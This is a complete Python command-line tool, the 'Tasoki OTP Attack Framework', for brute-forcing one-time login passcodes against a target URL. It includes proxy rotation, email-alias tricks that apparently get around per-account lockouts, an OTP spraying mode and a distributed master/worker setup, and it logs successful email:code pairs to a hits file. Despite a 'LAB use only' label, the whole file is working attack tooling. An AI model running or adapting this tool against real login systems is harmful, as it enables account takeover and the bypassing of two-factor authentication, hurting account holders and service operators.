#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import aiohttp
import asyncio
import itertools
import random
import time
import sys
import argparse
import socket
import json
import csv
from colorama import Fore, Style, init
from tqdm import tqdm

init(autoreset=True)


# ──────────────────────── Tasoki Core ────────────────────────
class Tasoki:
    def __init__(self, target_url, base_email, proxy_list=None, concurrency=10, success_keywords=None, rate_limit=None,
                 headers=None, cookies=None, output=None, silent=False, color=False,
                 filter_status=None, filter_size=None, filter_words=None, filter_lines=None):
        self.target_url = target_url
        self.base_email = base_email
        self.proxy_list = proxy_list or []
        self.proxy_cycle = itertools.cycle(self.proxy_list) if self.proxy_list else None
        self.semaphore = asyncio.Semaphore(concurrency)
        self.success_keywords = [k.lower() for k in (success_keywords or ["success", "valid", "welcome"])]
        self.start_time = time.time()
        self.sent_requests = 0
        self.rate_limit = rate_limit
        self._last_request = 0
        self.headers = headers or {}
        self.cookies = cookies or {}
        self.output = output
        self.silent = silent
        self.results = []
        self.progress = None
        self.color = color

        # فیلترها
        self.filter_status = set(map(int, filter_status or []))
        self.filter_size = set(map(int, filter_size or []))
        self.filter_words = set(map(int, filter_words or []))
        self.filter_lines = set(map(int, filter_lines or []))

    async def _respect_rate_limit(self):
        if not self.rate_limit:
            return
        elapsed = time.time() - self._last_request
        min_interval = 1.0 / self.rate_limit
        if elapsed < min_interval:
            await asyncio.sleep(min_interval - elapsed)
        self._last_request = time.time()

    async def send_request(self, session, email, otp, proxy=None, retries=3):
        async with self.semaphore:
            await self._respect_rate_limit()
            for attempt in range(retries):
                try:
                    async with session.post(
                        self.target_url,
                        data={"email": email, "otp": otp},
                        headers=self.headers,
                        cookies=self.cookies,
                        proxy=proxy,
                        timeout=aiohttp.ClientTimeout(total=8)
                    ) as resp:
                        text = await resp.text()
                        size = len(text)
                        words = len(text.split())
                        lines = text.count("\n") + 1
                        self.sent_requests += 1

                        # ====== فیلتر ======
                        if self.filter_status and resp.status not in self.filter_status:
                            return None, None
                        if self.filter_size and size not in self.filter_size:
                            return None, None
                        if self.filter_words and words not in self.filter_words:
                            return None, None
                        if self.filter_lines and lines not in self.filter_lines:
                            return None, None

                        elapsed = time.time() - self.start_time
                        rps = self.sent_requests / elapsed if elapsed > 0 else 0

                        # ====== رنگ بندی ======
                        if self.color:
                            tag = f"{Fore.RED}❌ FAIL{Style.RESET_ALL}"
                            if resp.status == 200 and (any(k in text.lower() for k in self.success_keywords)):
                                tag = f"{Fore.GREEN}✅ SUCCESS{Style.RESET_ALL}"
                        else:
                            tag = "FAIL"
                            if resp.status == 200 and (any(k in text.lower() for k in self.success_keywords)):
                                tag = "SUCCESS"

                        hit = tag.strip().endswith("SUCCESS")
                        if hit:
                            with open("hits.txt", "a") as f:
                                f.write(f"{email}:{otp} | {resp.status} | size={size}\n")

                        result = {
                            "email": email,
                            "otp": otp,
                            "status": resp.status,
                            "size": size,
                            "words": words,
                            "lines": lines,
                            "hit": hit
                        }
                        self.results.append(result)

                        if not self.silent:
                            print(f"[{tag}] {email}:{otp} | {resp.status} | size={size} | words={words} | lines={lines} | ⚡ RPS={rps:.2f}")

                        if self.progress:
                            self.progress.update(1)

                        return resp.status, text
                except Exception as e:
                    if attempt < retries - 1:
                        await asyncio.sleep(2 ** attempt)  # Backoff
                    else:
                        if not self.silent:
                            print(f"{Fore.YELLOW}[!] Error for {email}:{otp} | {e}{Style.RESET_ALL}")
                        return None, None

    async def brute_force_normal(self, otps):
        self.progress = tqdm(total=len(otps), desc="Progress", unit="req")
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=200)) as session:
            tasks = [self.send_request(session, self.base_email, otp) for otp in otps]
            return await asyncio.gather(*tasks)

    async def brute_force_with_proxies(self, otps):
        self.progress = tqdm(total=len(otps), desc="Progress", unit="req")
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=200)) as session:
            tasks = []
            for otp in otps:
                proxy = next(self.proxy_cycle) if self.proxy_cycle else None
                tasks.append(self.send_request(session, self.base_email, otp, proxy))
            return await asyncio.gather(*tasks)

    async def brute_force_email_increment(self, otps, step=2):
        self.progress = tqdm(total=len(otps), desc="Progress", unit="req")
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=200)) as session:
            tasks = []
            for i, otp in enumerate(otps):
                local, domain = self.base_email.split("@")
                email_variant = f"{local}+{i//step}@{domain}"
                tasks.append(self.send_request(session, email_variant, otp))
            return await asyncio.gather(*tasks)

    async def otp_spray(self, otp, count=100):
        self.progress = tqdm(total=count, desc="Progress", unit="req")
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=200)) as session:
            tasks = []
            for i in range(count):
                local, domain = self.base_email.split("@")
                email_variant = f"{local}+{i}@{domain}"
                tasks.append(self.send_request(session, email_variant, otp))
            return await asyncio.gather(*tasks)

    def save_results(self):
        if not self.output:
            return
        if self.output.endswith(".json"):
            with open(self.output, "w", encoding="utf-8") as f:
                json.dump(self.results, f, indent=2)
        elif self.output.endswith(".csv"):
            with open(self.output, "w", newline="", encoding="utf-8") as f:
                writer = csv.writer(f)
                writer.writerow(["email", "otp", "status", "size", "words", "lines", "hit"])
                for r in self.results:
                    writer.writerow([r["email"], r["otp"], r["status"], r["size"], r["words"], r["lines"], r["hit"]])


# ──────────────────────── Distributed Mode ────────────────────────
async def run_master(host, port, otps, workers_expected=1):
    print(f"🌐 Master listening on {host}:{port}, waiting for {workers_expected} workers...")
    server = await asyncio.start_server(lambda r, w: handle_worker(r, w, otps), host, port)
    async with server:
        await server.serve_forever()

async def handle_worker(reader, writer, otps):
    addr = writer.get_extra_info('peername')
    print(f"⚡ Worker connected: {addr}")
    for otp in otps:
        msg = json.dumps({"otp": otp}) + "\n"
        writer.write(msg.encode())
        await writer.drain()
    writer.close()
    await writer.wait_closed()
    print(f"🔌 Worker {addr} finished")

async def run_worker(master_host, master_port, tasoki: Tasoki, mode="normal"):
    reader, writer = await asyncio.open_connection(master_host, master_port)
    print(f"🔗 Connected to master {master_host}:{master_port}")
    tasks = []
    async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=200)) as session:
        while True:
            line = await reader.readline()
            if not line:
                break
            data = json.loads(line.decode())
            otp = str(data["otp"])
            if mode == "normal":
                tasks.append(tasoki.send_request(session, tasoki.base_email, otp))
        await asyncio.gather(*tasks)
    print("✅ Worker finished job.")


# ──────────────────────── CLI & Banner ────────────────────────
def print_banner():
    banner = r"""
███████████████████████████████████████████████████
█▌                                               ▐█
█▌ ████████╗ █████╗ ███████╗ ██████╗ ██╗  ██╗██╗ ▐█
█▌ ╚══██╔══╝██╔══██╗██╔════╝██╔═══██╗██║ ██╔╝██║ ▐█
█▌    ██║   ███████║███████╗██║   ██║█████╔╝ ██║ ▐█
█▌    ██║   ██╔══██║╚════██║██║   ██║██╔═██╗ ██║ ▐█
█▌    ██║   ██║  ██║███████║╚██████╔╝██║  ██╗██║ ▐█
█▌    ╚═╝   ╚═╝  ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝ ▐█
█▌                                               ▐█
███████████████████████████████████████████████████
                🚀 Tasoki (Allah o Akbar)
"""
    print(banner)


def parse_args():
    parser = argparse.ArgumentParser(
        description="🔥 Tasoki OTP Attack Framework (LAB use only!)",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter
    )
    parser.add_argument("-u", "--url", help="🎯 Target URL", required=False)
    parser.add_argument("-e", "--email", help="📧 Base email", default="test@gmail.com")
    parser.add_argument("-m", "--mode", help="⚔️  Attack mode", choices=["normal", "proxy", "increment", "spray", "master", "worker"], default="normal")
    parser.add_argument("-p", "--proxies", nargs="*", help="🌍 Proxy list", default=[])
    parser.add_argument("-c", "--concurrency", type=int, help="🔀 Concurrency level", default=10)
    parser.add_argument("-r", "--rate", type=int, help="⚡ Requests per second limit", default=None)
    parser.add_argument("-o", "--otp", help="🔑 Fixed OTP for spray mode", default="12345")
    parser.add_argument("--count", type=int, help="🔢 Count for spray mode", default=20)
    parser.add_argument("--master-host", default="0.0.0.0", help="🌐 Master host (distributed mode)")
    parser.add_argument("--master-port", type=int, default=9000, help="🔌 Master port (distributed mode)")
    parser.add_argument("--worker-host", default="127.0.0.1", help="🔗 Worker connect host")
    parser.add_argument("--worker-port", type=int, default=9000, help="🔗 Worker connect port")
    parser.add_argument("--headers", help="📑 Custom headers JSON file", default=None)
    parser.add_argument("--cookie", help="🍪 Custom Cookie string", default=None)
    parser.add_argument("--output", help="💾 Output file (json/csv)", default=None)
    parser.add_argument("--silent", action="store_true", help="🤫 Silent mode (only save hits)")

    # اضافه شده
    parser.add_argument("-C", "--color", action="store_true", help="🌈 Enable colored output like ffuf -c")
    parser.add_argument("--filter-status", nargs="*", help="🎯 Filter by status codes", default=[])
    parser.add_argument("--filter-size", nargs="*", help="📏 Filter by response size", default=[])
    parser.add_argument("--filter-words", nargs="*", help="🔤 Filter by word count", default=[])
    parser.add_argument("--filter-lines", nargs="*", help="📜 Filter by line count", default=[])

    return parser.parse_args()


# ──────────────────────── Main ────────────────────────
async def main():
    print_banner()
    args = parse_args()

    headers = {}
    if args.headers:
        with open(args.headers) as f:
            headers = json.load(f)

    cookies = {}
    if args.cookie:
        cookies = {"Cookie": args.cookie}

    if args.mode == "master":
        otps = [str(random.randint(10000, 99999)) for _ in range(args.count)]
        await run_master(args.master_host, args.master_port, otps, workers_expected=1)
        return
    elif args.mode == "worker":
        tasoki = Tasoki(args.url, args.email, proxy_list=args.proxies, concurrency=args.concurrency,
                        rate_limit=args.rate, headers=headers, cookies=cookies, output=args.output,
                        silent=args.silent, color=args.color,
                        filter_status=args.filter_status, filter_size=args.filter_size,
                        filter_words=args.filter_words, filter_lines=args.filter_lines)
        await run_worker(args.worker_host, args.worker_port, tasoki, mode="normal")
        return

    tasoki = Tasoki(args.url, args.email, proxy_list=args.proxies, concurrency=args.concurrency,
                    rate_limit=args.rate, headers=headers, cookies=cookies, output=args.output,
                    silent=args.silent, color=args.color,
                    filter_status=args.filter_status, filter_size=args.filter_size,
                    filter_words=args.filter_words, filter_lines=args.filter_lines)

    otps = [str(random.randint(10000, 99999)) for _ in range(args.count)]

    if args.mode == "normal":
        await tasoki.brute_force_normal(otps)
    elif args.mode == "proxy":
        await tasoki.brute_force_with_proxies(otps)
    elif args.mode == "increment":
        await tasoki.brute_force_email_increment(otps, step=2)
    elif args.mode == "spray":
        await tasoki.otp_spray(args.otp, count=args.count)

    tasoki.save_results()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        sys.exit(0)
